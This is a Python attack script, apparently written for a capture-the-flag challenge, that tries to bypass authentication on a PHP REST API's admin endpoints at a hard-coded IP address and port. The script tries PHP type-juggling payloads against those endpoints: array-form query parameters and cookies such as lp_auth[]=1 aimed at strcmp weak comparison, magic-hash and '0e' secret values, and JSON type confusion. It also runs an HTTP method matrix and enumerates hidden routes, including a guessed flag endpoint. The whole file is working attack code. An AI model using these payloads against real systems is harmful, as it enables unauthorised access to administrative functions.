# -*- coding: utf-8 -*-
"""t91: 击穿 admin handler 的鉴权
1) 类型混淆探测：数组/对象塞进 secret、以及所有可能参数，看是否泄漏 PHP Warning（拿到 /app/src 行号）
2) cookie 数组形态 lp_auth[]=1 等（PHP strcmp(array,str)==NULL==0 经典弱比较）
3) 方法矩阵 + 子路径路由
4) secret 的类型混淆弱比较（== 0 / == null / 0e / true）
"""
import hashlib, json, itertools, time
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()

def req(method, path, params=None, data=None, jsonb=None, headers=None, cookie=None):
    h = dict(UA)
    if headers: h.update(headers)
    if cookie is not None: h["Cookie"] = cookie
    for i in range(3):
        try:
            return S.request(method, BASE + path, params=params, data=data, json=jsonb,
                             headers=h, timeout=20, allow_redirects=False)
        except Exception:
            if i == 2: return None
            time.sleep(0.4)

ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"

def show(tag, r, baseline_len=76):
    if r is None:
        print("  %-58s TIMEOUT" % tag); return False
    interesting = (r.status_code != 403) or (len(r.content) != baseline_len) or ("Warning" in r.text) or ("Fatal" in r.text)
    if interesting:
        print("  *** %-56s st=%d len=%d" % (tag, r.status_code, len(r.content)))
        print("      ", r.text[:400].replace("\n", " "))
    return interesting

print("=== 基线 ===")
b1 = req("GET", ADM); print("  ADM ->", b1.status_code, len(b1.content), b1.text[:80])
b2 = req("GET", STA); print("  STA ->", b2.status_code, len(b2.content), b2.text[:80])

print("\n=== 1. 类型混淆：数组/对象/null 参数 ===")
paramsets = []
for pn in ["secret", "token", "key", "auth", "nonce", "user", "user_login", "pass", "password",
           "id", "name", "lp_auth", "sign", "sig", "hmac", "debug", "internal", "options", "format"]:
    paramsets += [
        ("%s[]=x" % pn), ("%s[a]=b" % pn), ("%s[0]=1" % pn),
    ]
for qs in paramsets:
    r = req("GET", ADM + "?" + qs); show("GET ADM ?" + qs, r)
    r = req("GET", STA + "?" + qs); show("GET STA ?" + qs, r)

# JSON body 类型混淆
for pn in ["secret", "token", "auth", "lp_auth", "user", "password"]:
    for val in ([1], {"a": 1}, None, 1, True):
        r = req("POST", ADM, jsonb={pn: val}); show("POST ADM json %s=%r" % (pn, val), r)
        r = req("POST", STA, jsonb={pn: val}); show("POST STA json %s=%r" % (pn, val), r)

print("\n=== 2. cookie 数组形态（strcmp/弱比较） ===")
cookie_forms = [
    "lp_auth[]=1", "lp_auth[a]=1", "lp_auth[0]=1", "lp_auth[]=",
    "lp_auth=1; lp_auth[]=0", "lp_auth[]=x; lp_auth=1",
    "lp_auth=Array", "lp_auth=true", "lp_auth=0e0", "lp_auth=00", "lp_auth=1.0",
    "lp_auth=%31", "lp_auth=1%00", "lp_auth=+1", "lp_auth= 1",
    "lp_admin[]=1", "lp_token[]=1", "lp_session[]=1", "lp_user[]=1",
    "auth[]=1", "admin[]=1", "is_admin[]=1", "role[]=admin",
    "lp_auth=1; lp_user[]=1", "lp_auth=1; lp_role[]=admin",
]
for c in cookie_forms:
    r = req("GET", ADM, cookie=c); show("GET ADM cookie[%s]" % c, r)
    r = req("GET", STA, cookie=c); show("GET STA cookie[%s]" % c, r)

print("\n=== 3. secret 弱比较（== 0 / null / 0e / true / 数组字面量） ===")
vals = ["0", "-0", "0e0", "0e1", "00", "0.0", "0x0", "0b0", " 0", "0 ", "false", "null",
        "0e123456789", "1e-999", "", "%00", "Array", "1 ", " 1", "+0", "-0.0",
        "0.0e0", "0000", "0e", "e0", "0.e0"]
for v in vals:
    r = req("GET", STA, params={"secret": v}); show("GET STA secret=%r" % v, r)
    r = req("GET", ADM, params={"secret": v}); show("GET ADM secret=%r" % v, r)
# 数组字面量：secret[]=0
for v in ["0", "1", "x"]:
    r = req("GET", STA + "?secret[]=" + v); show("GET STA secret[]=%s" % v, r)
    r = req("GET", STA + "?secret[a]=0"); show("GET STA secret[a]=0", r)

print("\n=== 4. 方法矩阵（9 条路由 × 8 方法） ===")
routes = ["/lp-json/lp/v2/ping", "/lp-json/lp/v2/tags", "/lp-json/lp/v2/posts",
          "/lp-json/lp/v2/search", "/lp-json/lp/v2/byids", "/lp-json/lp/v2/archive",
          "/lp-json/lp/v2/batch", "/lp-json/lp/v2/admin/stats", "/lp-json/lp/v2/admin/options"]
for route in routes:
    for m in ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD", "TRACE"]:
        r = req(m, route)
        if r is None: continue
        if r.status_code not in (200, 207, 403, 405):
            print("  *** %-6s %-32s st=%d len=%d %s" % (m, route, r.status_code, len(r.content), r.text[:120]))
        elif r.status_code == 405:
            print("  !405 %-6s %-32s len=%d %s" % (m, route, len(r.content), r.text[:120]))
        elif m not in ("GET",) and r.status_code == 200:
            print("  ?200 %-6s %-32s len=%d %s" % (m, route, len(r.content), r.text[:120]))

print("\n=== 5. 子路径路由（带 id / 嵌套资源） ===")
subs = ["/lp-json/lp/v2/posts/1", "/lp-json/lp/v2/posts/1/comments", "/lp-json/lp/v2/posts/999",
        "/lp-json/lp/v2/comments", "/lp-json/lp/v2/comments/1", "/lp-json/lp/v2/tags/1",
        "/lp-json/lp/v2/users", "/lp-json/lp/v2/users/1", "/lp-json/lp/v2/me",
        "/lp-json/lp/v2/auth", "/lp-json/lp/v2/login", "/lp-json/lp/v2/logout",
        "/lp-json/lp/v2/session", "/lp-json/lp/v2/config", "/lp-json/lp/v2/options",
        "/lp-json/lp/v2/settings", "/lp-json/lp/v2/flag", "/lp-json/lp/v2/health",
        "/lp-json/lp/v2/status", "/lp-json/lp/v2/version", "/lp-json/lp/v2/docs",
        "/lp-json/lp/v2/admin/options/1", "/lp-json/lp/v2/admin/users",
        "/lp-json/lp/v2/admin/flag", "/lp-json/lp/v2/admin/config"]
for s in subs:
    r = req("GET", s)
    if r is None: continue
    if r.status_code != 404 or "rest_no_route" not in r.text[:200]:
        print("  *** %-42s st=%d len=%d %s" % (s, r.status_code, len(r.content), r.text[:120]))
